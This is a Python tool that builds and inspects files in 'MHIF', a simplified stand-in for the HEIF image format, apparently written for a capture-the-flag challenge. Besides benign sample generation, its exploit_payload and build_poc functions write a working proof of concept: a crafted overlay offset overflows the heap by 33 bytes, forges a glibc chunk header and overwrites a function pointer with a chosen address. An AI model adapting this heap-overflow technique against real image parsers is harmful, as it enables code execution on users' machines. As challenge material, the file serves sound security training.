#!/usr/bin/env python3
"""MHIF file builder / inspector.

The MHIF format is a tiny, intentionally simplified stand-in for the HEIF
container. See include/mhif.h for the exact layout.
"""
from __future__ import annotations

import argparse
import struct
import sys
from dataclasses import dataclass
from typing import Optional

HEADER = struct.Struct("<4sHHII")
RECORD = struct.Struct("<HBBHHIIIIHHhhB7s")

MAGIC = b"MHIF"
VERSION = 1
KIND_IMAGE = 1
KIND_IOVL = 2
BLEND_OPAQUE = 0
BLEND_ALPHA = 1

# Constants of the challenge instance.
CANVAS_W = 128
CANVAS_H = 8
OVERLAY_W = 160
OVERLAY_H = 8
CHANNELS = 3
DX = -11  # 11 pixels * 3 bytes = 33 bytes of heap overflow
DY = 0


@dataclass
class Item:
    id: int
    kind: int
    channels: int
    width: int
    height: int
    data: bytes = b""
    alpha: bytes = b""
    base_id: int = 0
    overlay_id: int = 0
    dx: int = 0
    dy: int = 0
    blend: int = BLEND_OPAQUE


def build(items: list[Item]) -> bytes:
    """Serialize a list of items into a MHIF file."""
    table_size = HEADER.size + RECORD.size * len(items)
    payload_offset = table_size

    records = []
    payload = bytearray()

    for item in items:
        if item.kind == KIND_IMAGE:
            data = item.data
            alpha = item.alpha
            data_offset = payload_offset + len(payload)
            payload += data
            if alpha:
                alpha_offset = payload_offset + len(payload)
                payload += alpha
            else:
                alpha_offset = 0

            records.append(
                RECORD.pack(
                    item.id, item.kind, item.channels, item.width, item.height,
                    data_offset, len(data), alpha_offset, len(alpha),
                    0, 0, 0, 0, 0, b"\x00" * 7,
                )
            )
        elif item.kind == KIND_IOVL:
            records.append(
                RECORD.pack(
                    item.id, item.kind, 0, item.width, item.height,
                    0, 0, 0, 0,
                    item.base_id, item.overlay_id,
                    item.dx, item.dy, item.blend, b"\x00" * 7,
                )
            )
        else:
            raise ValueError(f"bad kind: {item.kind}")

    header = HEADER.pack(MAGIC, VERSION, 0, len(items), 0)
    return header + b"".join(records) + bytes(payload)


def build_file(
    *,
    canvas_w: int = CANVAS_W,
    canvas_h: int = CANVAS_H,
    overlay_w: int = OVERLAY_W,
    overlay_h: int = OVERLAY_H,
    channels: int = CHANNELS,
    dx: int = DX,
    dy: int = DY,
    blend: int = BLEND_ALPHA,
    canvas_data: Optional[bytes] = None,
    overlay_data: Optional[bytes] = None,
    alpha_data: Optional[bytes] = None,
) -> bytes:
    canvas_size = canvas_w * canvas_h * channels
    overlay_size = overlay_w * overlay_h * channels

    if canvas_data is None:
        canvas_data = bytes(canvas_size)
    if overlay_data is None:
        overlay_data = bytes(overlay_size)
    if alpha_data is None:
        alpha_data = bytes([255]) * (overlay_w * overlay_h)

    if len(canvas_data) != canvas_size:
        raise ValueError("bad canvas size")
    if len(overlay_data) != overlay_size:
        raise ValueError("bad overlay size")
    if len(alpha_data) != overlay_w * overlay_h:
        raise ValueError("bad alpha size")

    items = [
        Item(id=1, kind=KIND_IOVL, channels=0, width=canvas_w, height=canvas_h,
             base_id=2, overlay_id=3, dx=dx, dy=dy, blend=blend),
        Item(id=2, kind=KIND_IMAGE, channels=channels, width=canvas_w,
             height=canvas_h, data=canvas_data),
        Item(id=3, kind=KIND_IMAGE, channels=channels, width=overlay_w,
             height=overlay_h, data=overlay_data, alpha=alpha_data),
    ]
    return build(items)


def exploit_payload(win_addr: int) -> bytes:
    """The 33 bytes written past the canvas by the alpha overlay loop.

    Layout, relative to the first byte after the canvas (which is the
    glibc chunk header of the decode context):

        0x00  prev_size  = 0
        0x08  size       = 0x41   (malloc(48) -> chunk size 64 | PREV_INUSE)
        0x10  magic      = "OVLY"
        0x14  flags      = 0
        0x18  postprocess = win_addr
        0x20  label[0]   = 0
    """
    payload = bytearray(33)
    payload[8:16] = struct.pack("<Q", 0x41)
    payload[16:20] = struct.pack("<I", 0x594C564F)  # 'O','V','L','Y'
    payload[20:24] = struct.pack("<I", 0)
    payload[24:32] = struct.pack("<Q", win_addr)
    payload[32] = 0
    return bytes(payload)


def build_poc(win_addr: int, dx: int = DX, dy: int = DY) -> bytes:
    """Build the malicious file that overwrites ctx->postprocess."""
    overlay = bytearray(OVERLAY_W * OVERLAY_H * CHANNELS)

    # At dx == -11, the vulnerable loop writes 11 pixels starting at
    # canvas column 128 (the first byte after the canvas). Those bytes are
    # copied from overlay pixels 139..149 of the last row.
    first_src_pixel = 139
    row = OVERLAY_H - 1
    for i, value in enumerate(exploit_payload(win_addr)):
        pixel = first_src_pixel + i // 3
        channel = i % 3
        overlay[(row * OVERLAY_W + pixel) * CHANNELS + channel] = value

    return build_file(dx=dx, dy=dy, blend=BLEND_ALPHA, overlay_data=bytes(overlay))


def inspect(data: bytes) -> str:
    if len(data) < HEADER.size:
        return "truncated header"
    magic, version, flags, count, reserved = HEADER.unpack_from(data, 0)
    lines = [
        f"magic={magic!r} version={version} flags={flags} "
        f"items={count} reserved={reserved}"
    ]
    for i in range(count):
        off = HEADER.size + i * RECORD.size
        if off + RECORD.size > len(data):
            lines.append(f"[{i}] truncated record")
            break
        (item_id, kind, channels, width, height, data_off, data_size,
         alpha_off, alpha_size, base_id, overlay_id, dx, dy, blend,
         _reserved) = RECORD.unpack_from(data, off)
        lines.append(
            f"[{i}] id={item_id} kind={kind} {width}x{height}x{channels} "
            f"data=({data_off},{data_size}) alpha=({alpha_off},{alpha_size}) "
            f"base={base_id} overlay={overlay_id} dx={dx} dy={dy} blend={blend}"
        )
    return "\n".join(lines)


def _make_sample() -> bytes:
    w, h = 24, 16
    canvas = bytearray(w * h * 3)
    for y in range(h):
        for x in range(w):
            i = (y * w + x) * 3
            canvas[i + 0] = x * 10
            canvas[i + 1] = y * 15
            canvas[i + 2] = 0x40

    ow, oh = 8, 8
    overlay = bytearray(ow * oh * 3)
    alpha = bytearray(ow * oh)
    for y in range(oh):
        for x in range(ow):
            i = (y * ow + x) * 3
            overlay[i + 0] = 0xFF
            overlay[i + 1] = 0x20
            overlay[i + 2] = 0x20
            alpha[y * ow + x] = 160

    return build_file(
        canvas_w=w, canvas_h=h, overlay_w=ow, overlay_h=oh,
        channels=3, dx=6, dy=4, blend=BLEND_ALPHA,
        canvas_data=bytes(canvas), overlay_data=bytes(overlay),
        alpha_data=bytes(alpha),
    )


def main(argv: list[str]) -> int:
    parser = argparse.ArgumentParser(description="MHIF builder / inspector")
    sub = parser.add_subparsers(dest="command", required=True)

    p_sample = sub.add_parser("sample", help="write a benign sample file")
    p_sample.add_argument("output")

    p_poc = sub.add_parser("poc", help="write the malicious challenge file")
    p_poc.add_argument("output")
    p_poc.add_argument("--win", required=True, help="address of win_postprocess")
    p_poc.add_argument("--dx", type=int, default=DX)
    p_poc.add_argument("--dy", type=int, default=DY)

    p_inspect = sub.add_parser("inspect", help="dump a MHIF file")
    p_inspect.add_argument("input")

    args = parser.parse_args(argv)

    if args.command == "sample":
        with open(args.output, "wb") as fp:
            fp.write(_make_sample())
        print(f"wrote {args.output}")
        return 0

    if args.command == "poc":
        win = int(args.win, 0)
        with open(args.output, "wb") as fp:
            fp.write(build_poc(win, dx=args.dx, dy=args.dy))
        print(f"wrote {args.output} (win=0x{win:x}, dx={args.dx})")
        return 0

    if args.command == "inspect":
        with open(args.input, "rb") as fp:
            print(inspect(fp.read()))
        return 0

    return 1


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
